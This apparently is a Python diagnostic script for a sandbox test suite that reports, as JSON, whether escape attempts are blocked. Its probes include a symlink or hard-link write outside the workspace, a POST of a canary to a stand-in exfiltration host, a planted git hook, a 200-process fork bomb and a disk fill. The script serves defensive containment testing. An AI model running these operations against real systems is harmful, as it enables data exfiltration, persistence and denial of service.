"""Chẩn đoán 3.4: chạy lõi syscall của từng probe và in errno/lý do THẬT (JSON).
Có giới hạn như probe gốc. Chỉ dùng để lấy bằng chứng, không thay probe đã nộp.

  python3 probe_diag.py safe          # symlink,hardlink,exfil,git_hook (an toàn ở cả srt)
  python3 probe_diag.py all           # thêm fork,disk — CHỈ chạy trong container có pids/size limit
"""
import errno, json, os, subprocess, sys, urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
REPO = os.environ.get("D24_REPO_ROOT", os.path.dirname(WORKSPACE))
EXFIL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
FILL = os.environ.get("D24_FILL_PATH", os.path.join(WORKSPACE, "d24_fill.bin"))


def rec(op):
    try:
        op()
        return {"result": "LEAKED"}
    except OSError as e:
        return {"result": "blocked", "errno": errno.errorcode.get(e.errno, e.errno),
                "strerror": e.strerror, "exc": type(e).__name__}
    except Exception as e:
        return {"result": "error", "exc": type(e).__name__, "msg": str(e)[:120]}


def op_fork():
    procs = []
    try:
        for _ in range(200):
            procs.append(subprocess.Popen(["sleep", "5"]))
    finally:
        for p in procs:
            p.kill(); p.wait()


def op_disk():
    existed = os.path.exists(FILL)
    try:
        with open(FILL, "wb") as f:
            for _ in range(64):
                f.write(os.urandom(1 << 20)); f.flush()
    finally:
        if not existed and os.path.isfile(FILL):
            os.remove(FILL)


def _write_through(make_link, link):
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
    finally:
        if os.path.lexists(link):
            os.remove(link)


def op_symlink():
    _write_through(os.symlink, os.path.join(WORKSPACE, "diag_symlink"))


def op_hardlink():
    _write_through(os.link, os.path.join(WORKSPACE, "diag_hardlink"))


def op_exfil():
    urllib.request.urlopen(EXFIL, data=b"LOGIX_CANARY_diag", timeout=3)


def op_git_hook():
    hooks = os.path.join(REPO, ".git", "hooks")
    hook = os.path.join(hooks, "d24_diag_hook")
    existed = os.path.exists(hook)
    try:
        with open(hook, "w") as f:
            f.write("#!/bin/sh\n")
    finally:
        if not existed and os.path.lexists(hook):
            os.remove(hook)


SAFE = {"symlink_traversal": op_symlink, "hard_link": op_hardlink,
        "exfiltration": op_exfil, "git_hook_persist": op_git_hook}
RISKY = {"fork_bomb": op_fork, "disk_fill": op_disk}

if __name__ == "__main__":
    which = dict(SAFE)
    if len(sys.argv) > 1 and sys.argv[1] == "all":
        which = {**RISKY, **SAFE}
    out = {name: rec(op) for name, op in which.items()}
    print(json.dumps(out, indent=2, ensure_ascii=False))
